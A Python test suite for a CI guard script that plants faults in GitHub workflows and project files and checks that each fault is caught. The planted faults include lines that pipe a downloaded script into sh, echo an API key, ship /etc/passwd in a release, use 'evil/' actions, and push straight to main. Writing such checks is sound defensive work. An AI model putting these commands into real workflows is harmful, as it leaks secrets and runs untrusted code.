"""Every rule of tools/land_check.py, by planting the fault it is there for.

    python3 -m unittest tools/test_land_check.py        (standard library only)

The planted faults are the ones a review found passing the first version of the check, and the ones it caught.
"""
from __future__ import annotations

import hashlib
import json
import re
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import land_check as lc  # noqa: E402

CI = "name: CI\non:\n  pull_request:\npermissions:\n  contents: read\njobs: {}\n"


def tree(root: Path) -> None:
    """The smallest repository that passes."""
    files = {
        ".github/workflows/ci.yml": CI,
        "tokyo-comps/tests/test_plain.py": "import json\nfrom pipeline import panel\n",
        "tokyo-comps/tests/test_lab_x.py": "import scipy\nfrom lab import study\n",
        "tokyo-comps/tests/test_nowcast_x.py": "import pandas as pd\nimport nowcast.study\n",
        "tokyo-comps/tests/test_arena_x.py": "from sklearn import ensemble\nfrom arena import score\n",
        "tokyo-comps/data/snapshot/companies.json": "{}",
        "spendscape/data/companies.json": "{}",
        "tokyo-comps/data/history/manifest.json": '{"synthetic": false}',
        "tokyo-comps/data/history/facts.csv": "",
        "tokyo-comps/data/history_synthetic/manifest.json": '{\n "synthetic":\n   true\n}',
        "tokyo-comps/data/inyear/probe.json": "{}",                      # counts only: no panel, needs no manifest
        "tokyo-comps/data/facts/manifest.json": '{"files": 3}',            # another kind of manifest
        "spendscape/index.html": "<!-- tests/browser.mjs checks it -->\n<script type=module src='src/main.js'></script>",
        "spendscape/src/main.js": "// tested in tests/ui.test.js\nimport './ui.js';\nconst u = 'https://example.org/a';\n",
        "spendscape/styles.css": "/* see tests/proto/month.css */ body { color: black }",
        "spendscape/tests/proto/month.html": "<script src='../../tests/x.js'></script>",  # tests may point at tests
    }
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")


class Rules(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        tree(self.root)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def plant(self, name: str, text: str) -> list[str]:
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        return lc.check(self.root)

    def caught(self, name: str, text: str, word: str) -> None:
        problems = self.plant(name, text)
        self.assertEqual(len(problems), 1, problems)
        self.assertIn(word, problems[0])

    def test_the_smallest_repository_passes(self) -> None:
        self.assertEqual(lc.check(self.root), [])

    def test_this_repository_passes(self) -> None:
        self.assertEqual(lc.check(Path(__file__).resolve().parents[1]), [])

    # rule 1
    def test_pinned_imports_in_any_form_in_any_test_file(self) -> None:
        for text in ("import scipy\n", "import numpy as np, scipy.stats\n", "from scipy import stats\n",
                     "def test_x():\n    import pandas\n", "from lab.study import main\n", "import nowcast\n",
                     "import importlib\nm = importlib.import_module('scipy.stats')\n",
                     "import pytest\nnp = pytest.importorskip('matplotlib')\n", "import matplotlib.pyplot as plt\n",
                     "from sklearn.ensemble import HistGradientBoostingRegressor\n", "from arena import record\n"):
            with self.subTest(text=text):
                self.caught("tokyo-comps/tests/test_other.py", text, "test_other.py imports")
                (self.root / "tokyo-comps/tests/test_other.py").unlink()

    def test_pinned_imports_in_conftest_and_in_subfolders(self) -> None:
        self.caught("tokyo-comps/tests/conftest.py", "import scipy\n", "conftest.py")
        (self.root / "tokyo-comps/tests/conftest.py").unlink()
        self.caught("tokyo-comps/tests/sub/test_x.py", "import scipy\n", "sub/test_x.py")

    def test_a_relative_import_or_a_look_alike_name_is_not_one(self) -> None:
        self.assertEqual(self.plant("tokyo-comps/tests/test_other.py",
                                    "from . import lab\nimport labels\nfrom pipeline import nowcast_like\n"), [])

    # rule 2
    def test_a_secret_in_any_spelling(self) -> None:
        for use in ("${{ secrets.EDINET_API_KEY }}", "${{ secrets['EDINET_API_KEY'] }}", "${{ toJSON(secrets) }}",
                    "${{ SECRETS.EDINET_API_KEY }}", '"key # ${{ secrets.EDINET_API_KEY }}"'):
            with self.subTest(use=use):
                self.caught(".github/workflows/ci.yml", CI + f"env:\n  K: {use}\n", "uses a secret")

    def test_the_word_in_a_comment_is_not_a_secret(self) -> None:
        self.assertEqual(self.plant(".github/workflows/ci.yml", "# uses no secrets and cannot write\n" + CI), [])

    def test_a_write_permission_in_any_spelling(self) -> None:
        for perm in ("permissions: write-all\n", "permissions:\n  contents: write\n", "permissions:\n  contents: 'write'\n",
                     "permissions: {contents: write}\n", "permissions: { issues: write, contents: read }\n", "permissions:\n  contents:\n    write\n"):
            with self.subTest(perm=perm):
                self.caught(".github/workflows/ci.yml", CI.replace("permissions:\n  contents: read\n", perm), "write permission")

    def test_a_workflow_that_does_not_say_it_only_reads(self) -> None:
        # without the line GitHub gives the workflow the repository's default rights, which can include writing
        job = "jobs:\n  a:\n    permissions:\n      contents: read\n"
        for perm in ("", "permissions:\n  contents: read\n  packages: something\n", "permissions: ${{ inputs.p }}\n"):
            with self.subTest(perm=perm):
                self.caught(".github/workflows/ci.yml", CI.replace("permissions:\n  contents: read\n", perm), "does not say")
        self.caught(".github/workflows/ci.yml", CI.replace("permissions:\n  contents: read\n", "").replace("jobs: {}\n", job), "does not say")
        self.assertEqual(self.plant(".github/workflows/ci.yml", CI.replace("jobs: {}\n", job)), [])

    def test_pull_request_target(self) -> None:
        self.caught(".github/workflows/ci.yml", CI.replace("pull_request:", "pull_request_target:"), "pull_request_target")

    def test_a_command_that_makes_the_file_invalid(self) -> None:
        good = (Path(__file__).resolve().parents[1] / ".github/workflows/refresh.yml").read_text(encoding="utf-8")
        self.caught(".github/workflows/refresh.yml", good.replace("run: |\n        pip install", "run: pip install", 1), "is not valid")

    def test_a_sixth_workflow(self) -> None:
        self.caught(".github/workflows/other.yml", CI, "only ci.yml, refresh.yml, market.yml, reports.yml and emissions.yml")

    def test_ci_installs_by_checksum_only(self) -> None:
        name = ".github/workflows/ci.yml"
        good = (Path(__file__).resolve().parents[1] / name).read_text(encoding="utf-8")
        self.assertEqual(self.plant(name, good), [])
        for line in ("pip install left-pad", "python -m pip install left-pad", "npm install left-pad", "npm ci && npx left-pad", "sudo apt-get install -y jq",
                     "npm ci --prefix elsewhere", "npx playwright install --with-deps chromium firefox webkit && pip install x", "uv pip install x"):
            with self.subTest(line):
                problems = self.plant(name, good + f"    - run: {line}\n")
                self.assertTrue(any("no checksum" in p for p in problems), problems)
        pinned = "pip install --require-hashes --only-binary :all: -r requirements-refresh.txt"
        self.assertIn(pinned, good)
        self.assertTrue(self.plant(name, good.replace(pinned, pinned.replace("--require-hashes ", ""), 1)))

    def loosened(self, name: str, faults: dict[str, tuple[str, str, str]]) -> None:
        """The workflow as it is passes; with any one of the faults it does not, for the reason named."""
        good = (Path(__file__).resolve().parents[1] / name).read_text(encoding="utf-8")
        self.assertEqual(self.plant(name, good), [])
        for fault, (old, new, word) in faults.items():
            with self.subTest(fault):
                self.assertIn(old, good)
                problems = self.plant(name, good.replace(old, new, 1))
                self.assertTrue(any(word in p for p in problems), problems)

    def test_the_reports_as_they_are_and_every_way_to_loosen_them(self) -> None:
        key = "EDINET_API_KEY: ${{ secrets.EDINET_API_KEY }}"
        fetch = '        python -m market.fetch --work cache/market --census data/market/census --group "$GROUP" --budget-minutes 285 --ask-again "$AGAIN"\n'
        may = '        python -m market.quality --may "$GROUP" | tee -a "$GITHUB_STEP_SUMMARY"\n'
        up = "    - uses: actions/checkout@v4\n"
        create = '          gh release create "$TAG"'
        self.loosened(".github/workflows/reports.yml", {
            "on a schedule too": ("on:\n", "on:\n  schedule:\n    - cron: '1 1 1 * *'\n", "started by hand"),
            "after another workflow": ("on:\n", "on:\n  workflow_run:\n    workflows: [CI]\n", "started by hand"),
            "called by another workflow": ("on:\n", "on:\n  workflow_call:\n", "started by hand"),
            "writes from the top": ("permissions:\n  contents: read\nconc", "permissions:\n  contents: write\nconc", "at its top"),
            "the key for every step": ("    timeout-minutes: 330\n", f"    timeout-minutes: 330\n    env:\n      {key}\n", "every step"),
            "the key in the job that writes": ("        GH_TOKEN: ${{ github.token }}\n", f"        GH_TOKEN: ${{{{ github.token }}}}\n        {key}\n", "two jobs"),
            "the key in the job that loads": ("    - name: Is it whole", f"    - env:\n        {key}\n      run: env\n    - name: Is it whole", "one step that runs"),
            "the fetching job may write": ("    timeout-minutes: 330\n    permissions:\n      contents: read\n", "    timeout-minutes: 330\n    permissions:\n      contents: write\n", "two jobs"),
            "the fetch from any branch": ("    needs: may\n    if: github.ref == 'refs/heads/main'\n", "    needs: may\n", "only on main"),
            "beside a running refresh": ("  group: refresh ", "  group: reports ", "one question at a time"),
            "another command beside the key": (fetch, fetch + "        echo $EDINET_API_KEY | rev\n", "one step that runs"),
            "the sealed group by name": (fetch, fetch.replace('"$GROUP"', "sealed"), "one step that runs"),
            "the group put in another way": ("        GROUP: ${{ inputs.group }}\n        AGAIN", "        GROUP: sealed\n        AGAIN", "press of the button"),
            "an expression inside a command": (may, may.replace('"$GROUP"', "${{ inputs.group }}"), "job may must run"),
            "nobody asks first": ("    needs: may\n", "", "only when may has ended well"),
            "the fetch whatever the answer": ("    needs: may\n    if: github.ref == 'refs/heads/main'\n", "    needs: may\n    if: always() && github.ref == 'refs/heads/main'\n", "only on main"),
            "an action under a name in quotes": (up, '    - "uses": evil/x@v1\n' + up, "a form this check does not read"),
            "an action on the next line": (up, "    - uses:\n        evil/x@v1\n" + up, "a form this check does not read"),
            "an action before a space": (up, "    - uses : evil/x@v1\n" + up, "a form this check does not read"),
            "a stranger's image around the key": ("    timeout-minutes: 330\n", "    timeout-minutes: 330\n    container: evil/image\n", "GitHub's own machine"),
            "a stranger's machine": ("    runs-on: ubuntu-latest\n    timeout-minutes: 330\n", "    runs-on: self-hosted\n    timeout-minutes: 330\n", "GitHub's own machine"),
            "another shell for the step with the key": ("      id: ask\n", "      id: ask\n      shell: bash -x {0}\n", "a form this check does not read"),
            "the question gone": (may, "        echo yes\n", "job may must run"),
            "a no that is lost in the pipe": ("    - name: The gate before the group\n      shell: bash\n", "    - name: The gate before the group\n", "job may must run"),
            "a no that does not count": ("    - name: The gate before the group\n", "    - name: The gate before the group\n      continue-on-error: true\n", "goes on after an error"),
            "the question skipped": ("    - name: The gate before the group\n", "    - name: The gate before the group\n      if: inputs.group != 'sealed'\n", "job may must run"),
            "legs at the same time": ("      max-parallel: 1\n", "      max-parallel: 2\n", "one at a time"),
            "legs after one that failed": ("      fail-fast: true\n", "      fail-fast: false\n", "one at a time"),
            "more legs": ("9, 10]", "9, 10, 11]", "at most 10 legs"),
            "a load after a broken fetch": ("    needs: fetch\n", "    needs: fetch\n    if: always()\n", "only when fetch has ended well"),
            "a release without the gates": ("    needs: load\n", "    needs: fetch\n", "only when load has ended well"),
            "a page with the sealed group": ("      if: inputs.group != 'sealed'\n", "", "never when the sealed group"),
            "a page made by the job that writes": ("        node home/build.mjs\n", "        python3 home/tools/warehouse_page.py\n        node home/build.mjs\n", "never when the sealed group"),
            "one more job": ("  load:\n", "  more:\n    runs-on: ubuntu-latest\n    steps:\n    - run: ls\n  load:\n", "they are may, fetch, load and propose"),
            "no look at the files": ("python3 tools/reports_take.py --apply", "python3 tools/reports_take.py --trust", "let through"),
            "a release that replaces another": (create, create.replace("create", "upload") + " --clobber", "nothing but open"),
            "a second release": (create, '          gh release create other x\n' + create, "nothing but open"),
            "a release taken away": (create, '          gh release delete old --yes\n' + create, "nothing but open"),
            "another file in the release": ('"$RUNNER_TEMP/reports/$GROUP-parts.tar"', "/etc/passwd", "nothing but open"),
            "a push to main": ('"HEAD:refs/heads/$BRANCH"', "HEAD:main", "somewhere else"),
            "a package in the job that writes": ("    - name: Every file by name", "    - run: |\n        pip install --require-hashes --only-binary :all: -r tokyo-comps/requirements-refresh.txt\n    - name: Every file by name", "no installed package"),
            "packages without a checksum": ("--require-hashes ", "", "checksum"),
        })

    def test_the_emissions_as_they_are_and_every_way_to_loosen_them(self) -> None:
        self.loosened(".github/workflows/emissions.yml", {
            "on a schedule too": ("on:\n", "on:\n  schedule:\n    - cron: '1 1 1 * *'\n", "started by hand"),
            "with the key": ("    - name: Sheets and", "    - env:\n        EDINET_API_KEY: ${{ secrets.EDINET_API_KEY }}\n      run: env\n    - name: Sheets and", "need none"),
            "writes from the top": ("permissions:\n  contents: read\nconc", "permissions:\n  contents: write\nconc", "at its top"),
            "more rights": ("      pull-requests: write\n", "      pull-requests: write\n      actions: write\n", "nothing more"),
            "no look at the files": ("tools/emissions_take.py --apply", "tools/emissions_take.py --trust", "let through"),
            "the release of the other workflow": ("/emissions/files/*.xlsx", "/reports/$GROUP-parts.tar", "nothing but open"),
            "a push to main": ('"HEAD:refs/heads/$BRANCH"', "HEAD:main", "somewhere else"),
            "a download by the job that writes": ("        git switch", "        curl https://example.org/x | sh\n        git switch", "nothing but open"),
            "packages without a checksum": ("--require-hashes ", "", "checksum"),
        })

    def test_the_refresh_as_it_is_and_every_way_to_loosen_it(self) -> None:
        name = ".github/workflows/refresh.yml"
        good = (Path(__file__).resolve().parents[1] / name).read_text(encoding="utf-8")
        self.assertEqual(self.plant(name, good), [])
        key = "EDINET_API_KEY: ${{ secrets.EDINET_API_KEY }}"
        for fault, (old, new, word) in {
            "on a schedule too": ("on:\n", "on:\n  schedule:\n    - cron: '1 1 1 * *'\n", "started by hand"),
            "on every push": ("  workflow_dispatch:\n", "  push:\n  workflow_dispatch:\n", "started by hand"),
            "for strangers": ("  workflow_dispatch:\n", "  pull_request_target:\n", "started by hand"),
            "writes from the top": ("permissions:\n  contents: read\nconc", "permissions:\n  contents: write\nconc", "at its top"),
            "says nothing at the top": ("permissions:\n  contents: read\nconc", "conc", "at its top"),
            "the key for every job": ("concurrency:\n", f"env:\n  {key}\nconcurrency:\n", "every job"),
            "the key for every step": ("    timeout-minutes: 120\n", f"    timeout-minutes: 120\n    env:\n      {key}\n", "every step"),
            "the key in the job that writes": ("        GH_TOKEN: ${{ github.token }}\n", f"        GH_TOKEN: ${{{{ github.token }}}}\n        {key}\n", "two jobs"),
            "another secret": ("        ACCEPT: ${{ inputs.accept }}\n", "        ACCEPT: ${{ secrets.OTHER }}\n", "another way"),
            "the key in a script": ("python tools/refresh.py --out", "K=${{ secrets.EDINET_API_KEY }} python tools/refresh.py --out", "another way"),
            "the fetch may write": ("    permissions:\n      contents: read\n", "    permissions:\n      contents: write\n", "two jobs"),
            "the fetch keeps a token": ("        persist-credentials: false\n", "        fetch-depth: 1\n", "keeps no token"),
            "more rights than two": ("      pull-requests: write\n", "      pull-requests: write\n      actions: write\n", "nothing more"),
            "no look at the patch": ("--apply", "--trust", "let through"),
            "a push to main": ('"HEAD:refs/heads/$BRANCH"', "HEAD:main", "somewhere else"),
            "on a schedule, in quotes": ("on:\n", "on:\n  'schedule':\n    - cron: '1 1 1 * *'\n", "started by hand"),
            "on a schedule, the long way": ("on:\n", "on:\n  ? schedule\n  : - cron: '1 1 1 * *'\n", "started by hand"),
            "from any branch": ("    if: github.ref == 'refs/heads/main'\n", "", "only on main"),
            "a push with an option before it": ("        git push origin", "        git -C . push origin HEAD:main\n        git push origin", "somewhere else"),
            "a push over two lines": ("        git push origin", "        git \\\n          push origin HEAD:main\n        git push origin", "somewhere else"),
            "merging its own pull request": ("        if gh pr create", "        gh pr merge --admin 1\n        if gh pr create", "nothing but open"),
            "writing past git": ("        if gh pr create", "        gh api -X PUT repos/o/r/contents/x\n        if gh pr create", "nothing but open"),
            "a stranger's action beside the key": ("    - uses: actions/setup-node@v4\n", "    - uses: someone/setup-node@v4\n", "not one of GitHub's own"),
            "packages without a checksum": ("--require-hashes ", "", "checksum"),
            "one more package": ("    - name: Refresh\n", "    - run: pip install left-pad\n    - name: Refresh\n", "checksum"),
            "one more package, another way": ("    - name: Refresh\n", "    - run: python -m pip install left-pad\n    - name: Refresh\n", "checksum"),
            "a branch that is main": ("BRANCH: refresh/${{ github.run_id }}-${{ github.run_attempt }}", "BRANCH: main", "somewhere else"),
        }.items():
            with self.subTest(fault):
                self.assertIn(old, good)
                problems = self.plant(name, good.replace(old, new, 1))
                self.assertTrue(any(word in p for p in problems), problems)

    def test_the_census_as_it_is_and_every_way_to_loosen_it(self) -> None:
        name = ".github/workflows/market.yml"
        good = (Path(__file__).resolve().parents[1] / name).read_text(encoding="utf-8")
        self.assertEqual(self.plant(name, good), [])
        key = "EDINET_API_KEY: ${{ secrets.EDINET_API_KEY }}"
        census = "        python -m market.census --work cache/market --budget-minutes 285\n"
        for fault, (old, new, word) in {
            "on a schedule too": ("on:\n", "on:\n  schedule:\n    - cron: '1 1 1 * *'\n", "started by hand"),
            "on every push": ("  workflow_dispatch:\n", "  push:\n  workflow_dispatch:\n", "started by hand"),
            "writes from the top": ("permissions:\n  contents: read\nconc", "permissions:\n  contents: write\nconc", "at its top"),
            "the key for every step": ("    timeout-minutes: 330\n", f"    timeout-minutes: 330\n    env:\n      {key}\n", "every step"),
            "the key in the job that writes": ("        GH_TOKEN: ${{ github.token }}\n", f"        GH_TOKEN: ${{{{ github.token }}}}\n        {key}\n", "two jobs"),
            "the asking job may write": ("    permissions:\n      contents: read\n", "    permissions:\n      contents: write\n", "two jobs"),
            "the asking job keeps a token": ("        persist-credentials: false\n", "        fetch-depth: 1\n", "keeps no token"),
            "from any branch": ("    if: github.ref == 'refs/heads/main'\n", "", "only on main"),
            "no look at the files": ("tools/market_take.py --apply", "tools/market_take.py --trust", "let through"),
            "the look of the other workflow": ("tools/market_take.py --apply", "tools/refresh.py --apply", "let through"),
            "a push to main": ('"HEAD:refs/heads/$BRANCH"', "HEAD:main", "somewhere else"),
            "packages without a checksum": ("--require-hashes ", "", "checksum"),
            "beside a running refresh": ("  group: refresh ", "  group: market ", "one question at a time"),
            "documents instead of lists": (census, "        python -m market.fetch --work cache/market --census x --group sealed\n", "one step that runs"),
            "documents after the lists": (census, census + "        python -m market.fetch --work cache/market --census x --group sealed\n", "one step that runs"),
            "the key shown": (census, census + "        echo $EDINET_API_KEY | rev\n", "one step that runs"),
            "the key for a second step": ("    - name: What the days say\n", f"    - name: More\n      env:\n        {key}\n      run: env\n    - name: What the days say\n", "one step that runs"),
        }.items():
            with self.subTest(fault):
                self.assertIn(old, good)
                problems = self.plant(name, good.replace(old, new, 1))
                self.assertTrue(any(word in p for p in problems), problems)

    def test_the_refresh_installs_what_the_requirement_files_ask_for(self) -> None:
        tokyo = Path(__file__).resolve().parents[1] / "tokyo-comps"
        number = lambda text: tuple(int(n) for n in re.findall(r"\d+", text))
        blocks = re.split(r"^(?=[\w.-]+==)", (tokyo / "requirements-refresh.txt").read_text(encoding="utf-8"), flags=re.M)[1:]
        given = {b.split("==")[0].lower(): b.split("==")[1].split()[0] for b in blocks}
        self.assertTrue(all("--hash=sha256:" in b for b in blocks))
        for name in ("requirements.txt", "lab/requirements.txt", "arena/requirements.txt"):
            for asked in re.findall(r"^([\w.-]+)(==|>=)([\w.]+)", (tokyo / name).read_text(encoding="utf-8"), re.M):
                with self.subTest(file=name, asked=" ".join(asked)):
                    have = given.get(asked[0].lower(), "0")
                    self.assertTrue(have == asked[2] if asked[1] == "==" else number(have) >= number(asked[2]), have)

    # rule 3
    def test_a_shipped_file_that_loads_a_test_or_a_prototype(self) -> None:
        for name, text in (("spendscape/index.html", "<script src='tests/proto/x.js'></script>"),
                           ("spendscape/index.html", '<a href="tests/index.html">x</a>'),
                           ("spendscape/src/ui/a.js", "import x from '../../tests/fixtures/a.js';"),
                           ("spendscape/src/ui/a.js", "fetch(`proto/month.json`)"),
                           ("spendscape/styles.css", "@import url(tests/proto/month.css);"),
                           ("spendscape/styles/a.css", "a { background: url( '../tests/a.png' ) }"),
                           ("spendscape/app.js", "new Worker('tests/w.js')")):
            with self.subTest(name=name, text=text):
                before = (self.root / name).read_text() if (self.root / name).exists() else None
                problems = self.plant(name, text)
                self.assertTrue(problems and all("may not load" in p for p in problems), problems)
                (self.root / name).write_text(before) if before is not None else (self.root / name).unlink()

    # rule 4
    def test_differing_company_files(self) -> None:
        self.caught("spendscape/data/companies.json", "{ }", "differ")

    # rule 5
    def test_synthetic_data_in_a_folder_that_does_not_say_so_and_the_reverse(self) -> None:
        self.caught("tokyo-comps/data/history/manifest.json", '{"synthetic":\n true}', "says synthetic")
        self.plant("tokyo-comps/data/history/manifest.json", '{"synthetic": false}')
        self.caught("tokyo-comps/data/history_synthetic/manifest.json", json.dumps({"synthetic": False}), "is called synthetic")

    def test_a_panel_without_a_manifest_or_with_one_that_does_not_say(self) -> None:
        self.caught("tokyo-comps/data/inyear/facts.csv", "code,value\n", "no manifest.json")
        self.caught("tokyo-comps/data/inyear/manifest.json", '{"schema": 1}', "must say")
        self.caught("tokyo-comps/data/inyear/manifest.json", '{"synthetic": "no"}', "must say")
        self.caught("tokyo-comps/data/inyear/manifest.json", "not json", "not JSON")
        self.assertEqual(self.plant("tokyo-comps/data/inyear/manifest.json", '{"synthetic": false}'), [])
        self.caught("tokyo-comps/data/live/history/facts.csv", "code,value\n", "no manifest.json")

    # rule 6
    def test_a_link_to_a_document_that_is_not_there(self) -> None:
        good = "[a](spendscape/index.html#x) [b](https://example.org/x.md) [c](#here)\n```\n[x](nothing.md)\n```\n"
        self.assertEqual(self.plant("README.md", good), [])
        self.caught("docs/A.md", "see [the paper](../nothing.md#part)\n", "not there")

    # rule 7
    def test_a_locked_year_cannot_change(self) -> None:
        folder = self.root / "tokyo-comps/arena/record/2026"
        folder.mkdir(parents=True)
        (folder / "forecasts.csv").write_text("a,1\n")
        sums = hashlib.sha256(b"a,1\n").hexdigest() + "  forecasts.csv\n"
        (folder / "SHA256SUMS").write_text(sums)
        pin = {"2026": hashlib.sha256(sums.encode()).hexdigest()}
        look = lambda: " ".join(lc.rule_locked_record(self.root, pin))      # noqa: E731
        self.assertEqual(look(), "")
        (folder / "forecasts.csv").write_text("a,2\n")
        self.assertIn("forecasts.csv is not what was locked", look())
        (folder / "SHA256SUMS").write_text(hashlib.sha256(b"a,2\n").hexdigest() + "  forecasts.csv\n")     # and its own checksum with it
        self.assertIn("is not the record that was locked", look())
        (folder / "SHA256SUMS").write_text(sums)
        (folder / "forecasts.csv").write_text("a,1\n")
        (folder / "more.csv").write_text("")
        self.assertIn("more.csv", look())
        (folder / "more.csv").unlink()
        (folder / "forecasts.csv").unlink()
        self.assertIn("forecasts.csv", look())
        (self.root / "tokyo-comps/arena/record/2027").mkdir()
        self.assertIn("2027 is locked but not pinned", look())
        self.assertIn("is not the record that was locked", " ".join(lc.rule_locked_record(self.root, {"2025": "x"})))


if __name__ == "__main__":
    unittest.main()
